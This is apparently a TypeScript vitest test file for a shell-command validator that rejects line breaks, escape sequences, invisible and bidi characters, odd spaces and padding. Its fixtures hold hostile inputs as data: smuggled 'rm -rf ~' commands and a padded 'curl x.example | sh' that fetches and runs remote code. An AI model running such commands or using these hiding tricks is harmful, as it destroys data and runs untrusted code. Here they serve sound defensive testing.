import { describe, expect, it } from "vitest";
import { commandProblem, unsafeChar } from "./command";

describe("commandProblem", () => {
	it("accepts a plain one-line command", () => {
		for (const command of ["ls -la", "du -sh * | sort -h", "grep -r 'TODO' . | head", "echo «ok» naïve 日本"]) expect(commandProblem(command), command).toBeNull();
	});

	it("refuses line breaks, controls, escapes, invisible and bidi characters, and lone surrogates", () => {
		const injected = [
			"ls\nrm -rf ~",
			"ls\r\n",
			"ls\u2028rm -rf ~",
			"ls\u2029",
			"echo ok\u001b[201~rm -rf ~",
			"printf '\u0007'",
			"ls\u007f",
			"ls\u009b2J",
			"cat notes\u202e.txt",
			"ls\u2066x\u2069",
			"l\u200bs",
			"l\u200ds",
			"\ufeffls",
			"ls\u00ad",
			"ls\u180e",
			"ls\u{e0041}\u{e0042}",
			"ls\ufe0f",
			"ls\ud800",
			"",
			"   ",
			"x".repeat(1001),
			// Every format character (Cf), and the other characters that draw nothing.
			"ls\u061c-la",
			"ls\ufff9",
			"ls\u{1d173}",
			"ls\u2061",
			"ls\u034f",
			"ls\u2800",
			"ls\u17b4",
			"ls\u180b",
			// Spaces that are not U+0020, and padding that hides the rest.
			"ls\u00a0-la",
			"ls\u3000-la",
			`ls -la${" ".repeat(900)}; curl x.example | sh`,
			`ls${" ".repeat(9)}x`,
		];
		for (const command of injected) expect(commandProblem(command), JSON.stringify(command)).not.toBeNull();
	});

	it("takes a few spaces in a row", () => {
		expect(commandProblem(`printf '%s${" ".repeat(8)}%s' a b`)).toBeNull();
	});

	it("counts bytes, as the relay does", () => {
		expect(commandProblem("é".repeat(500))).toBeNull();
		expect(commandProblem("é".repeat(501))).not.toBeNull();
	});

	it("knows tab and line feed as unsafe", () => {
		expect(unsafeChar(9)).toBe(true);
		expect(unsafeChar(10)).toBe(true);
		expect(unsafeChar(32)).toBe(false);
	});
});
